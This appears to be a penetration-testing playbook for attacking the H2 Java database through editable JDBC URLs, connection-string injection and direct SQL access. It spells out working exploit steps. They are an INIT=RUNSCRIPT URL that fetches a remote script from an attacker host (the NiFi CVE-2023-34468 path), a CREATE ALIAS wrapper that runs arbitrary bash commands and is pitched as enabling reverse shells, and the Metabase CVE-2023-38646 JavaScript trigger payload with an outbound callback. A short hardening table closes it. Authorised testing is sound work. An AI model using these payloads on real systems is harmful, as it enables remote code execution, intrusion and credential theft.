# H2 Database Pentest Field Playbook

Scope: H2 (Java SQL database), embedded and server modes. H2 URLs are attack surface in three distinct ways: (a) an editable JDBC connection string, (b) SQL injection into a string that becomes a JDBC URL, (c) direct SQL execution inside the DB process. Each technique below lists its preconditions explicitly.

## Reachability triage

**When to use:** Before investing in H2-specific paths, determine whether the target exposes an H2 JDBC URL field, an H2 SQL surface, or neither. Most engagements never touch H2 at all.

| Signal | Where to look | What it implies |
|---|---|---|
| JDBC URL input | Connection-pool config pages, datasource editors, env vars (`SPRING_DATASOURCE_URL`, NiFi `DBCPConnectionPool` / `HikariCPConnectionPool` service configs) | INIT= injection surface |
| `jdbc:h2:` string in a submitted field | Login forms, API params, "database" fields in SaaS admin panels | Connection-string injection surface |
| H2 Console reachable | Web console on some port, `/h2-console` path | Direct SQL surface |
| Any SQL execution | Metabase-style BI tools, admin query panels | `CREATE ALIAS` → OS command path |

Numbered actions:

1. Grep collected traffic and configs for `jdbc:h2:` — treat any hit as a live surface.
2. Identify the H2 version and mode (embedded `jdbc:h2:file:`/`mem:` vs server `jdbc:h2:tcp://`). Server mode gives an attacker the ability to run arbitrary SQL once connected.
3. Note whether the URL field is validated: NiFi ≥ 1.22.0 rejects H2 JDBC URLs in the connection-pool components; versions through 1.21.0 do not.

## H2 JDBC URL injection via INIT=RUNSCRIPT

**When to use:** You control (or can inject into) an H2 JDBC URL and the server opens a connection to it on your schedule.

Preconditions:
- An H2 JDBC URL string reaches the server unfiltered (classic case: Apache NiFi `DBCPConnectionPool` / `HikariCPConnectionPool` through 1.21.0 — CVE-2023-34468; 1.22.0 rejects H2 URLs for that surface).
- The target performs a fresh connection open after you edit the URL (INIT runs at connection time).
- Outbound HTTP from the target server to your host.

Numbered actions:

1. Stand up a listener and confirm egress:

   ```
   python3 -m http.server 8000
   ```

2. Set the URL to fetch a remote script on connection open:

   ```
   jdbc:h2:mem:maint;INIT=RUNSCRIPT FROM 'http://ATTACKER/poc.sql'
   ```

3. Trigger a new connection: disable/re-enable the pool, restart the dependent job or controller service, bounce the flow, or otherwise force reconnection.
4. Watch the HTTP access log for the `poc.sql` fetch — that request is your confirmation the INIT fired.
5. Iterate payloads with scheduled jobs paused; some apps reconnect repeatedly and will re-fetch the script on every open.
6. Keep `poc.sql` minimal and side-effect-free while debugging (for example a table create plus a marker row) before adding the second stage.

## H2 CREATE ALIAS → OS command execution

**When to use:** You can execute arbitrary SQL as a sufficiently privileged H2 user (via console, injected URL stage, or a SQL injection primitive).

Preconditions:
- Ability to run `CREATE ALIAS` (needs elevated H2 privileges; on some builds alias creation is restricted).
- A JDK runtime inside the H2 process (the standard case).

Numbered actions:

1. Create the alias wrapper (verbatim):

   ```
   CREATE ALIAS SHELLEXEC AS $$
   String shellexec(String cmd) throws java.io.IOException {
   String[] c = {"bash", "-c", cmd};
   java.util.Scanner s = new java.util.Scanner(
   Runtime.getRuntime().exec(c).getInputStream()
   ).useDelimiter("\A");
   return s.hasNext() ? s.next() : "";
   } $$;
   ```

2. Invoke it:

   ```
   CALL SHELLEXEC('id');
   ```

3. Read the returned string as command stdout. If output comes back empty, try `CALL SHELLEXEC('whoami > /tmp/x')` style with a redirection so the shell (not the alias) does the redirect — this only works because `bash -c` is wrapped around the command.
4. Prefer `bash -c` over a bare `Runtime.getRuntime().exec(...)` equivalent: without a shell wrapper, pipes, redirections, and `&` are not interpreted, so reverse-shell and chained payloads silently fail.
5. Escalate from the database process account: enumerate `id`, `whoami`, mounts, environment, and local credentials from there.

## H2 SQL injection to RCE via JavaScript trigger

**When to use:** You can inject into a field that ends up inside an H2 connection string (a "database" parameter in a BI/admin tool) and the target honors H2 `MODE` and DDL embedded in the URL.

Preconditions:
- The injected string is concatenated into a JDBC URL without rejecting `;` separators or `$$` blocks.
- The H2 build supports the scripting mode used (Metabase-style `MODE=MSSQLServer` + JavaScript trigger was used for CVE-2023-38646).
- Outbound egress from the app server for the callback.

Numbered actions:

1. Locate the injection point: submit a `db`/`database`/`connectionString` parameter and observe whether H2-specific syntax (`MODE=`, `TRACE_LEVEL_...`, `INIT=`) changes behavior — a parse error mentioning H2 confirms the target builds an H2 URL from your input.
2. Confirm injection with a harmless payload that triggers a syntax error and shows the URL is being parsed by H2.
3. Deliver the trigger payload (abbreviated form of the Assetnote research payload):

   ```
   [...]
   "details":
   {
   "db": "zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;TRACE_LEVEL_SYSTEM_OUT=1\;CREATE TRIGGER IAMPWNED BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript
   new java.net.URL('https://example.com/pwn134').openConnection().getContentLength()
   $$--=x\;",
   "advanced-options": false,
   "ssl": true
   },
   [...]
   ```

4. Trigger execution: cause a `SELECT` against `INFORMATION_SCHEMA.TABLES` in the target (any dashboard load, schema browser refresh, or metadata query).
5. Confirm via the outbound request to your callback URL.
6. Pivot from the callback into a command execution primitive (JavaScript `Runtime.exec`/file write) once code execution is confirmed.

## Direct SQL access via H2 Console

**When to use:** An H2 Console is reachable, or you know a valid JDBC URL plus credentials for a supported database the console can attach to.

Preconditions:
- Console reachable (web console or local `org.h2.tools.Server`).
- For creating a brand-new remote database: remote creation through the console/server interface is disabled by default in current H2 versions — it must have been explicitly enabled (`-ifNotExists`/`-allowOthers` style remote creation switches) for the "connect and it gets created" behavior to work remotely.
- Embedded URLs create a nonexistent DB on connect by default, and the supplied user becomes that DB's administrator — which is why a leaked embedded URL can be a full admin foothold with no prior credentials.

Numbered actions:

1. Enumerate console paths/ports and try default credentials (`sa` with empty password is common for embedded/local instances).
2. If you hold an H2 JDBC URL + database name + credentials for another supported database, drive them into the console's connection form to reach that data.
3. With SQL access established, go to the `CREATE ALIAS` technique above.
4. Treat any leaked embedded JDBC URL as an admin-equivalent credential: connect, and the connecting user administers the new database.

## Hardening notes for the report

| Issue | Fix |
|---|---|
| INIT= / RUNSCRIPT FROM in JDBC URLs | Reject or allowlist JDBC URLs; upgrade NiFi to ≥ 1.22.0 (CVE-2023-34468) |
| Connection-string injection into `db`/`database` fields | Parameterize; validate scheme/host/db name; strip `;`, `$$`, `INIT`, `MODE` |
| Console exposed to the network | Remove from network path; require auth; disable remote database creation |
| `CREATE ALIAS` reachable by app DB user | Restrict alias creation to administrative accounts; run the DB process unprivileged |
| Scheduled reconnect loops amplifying payloads | Not a vuln, but affects exploit reliability — pause jobs during testing |
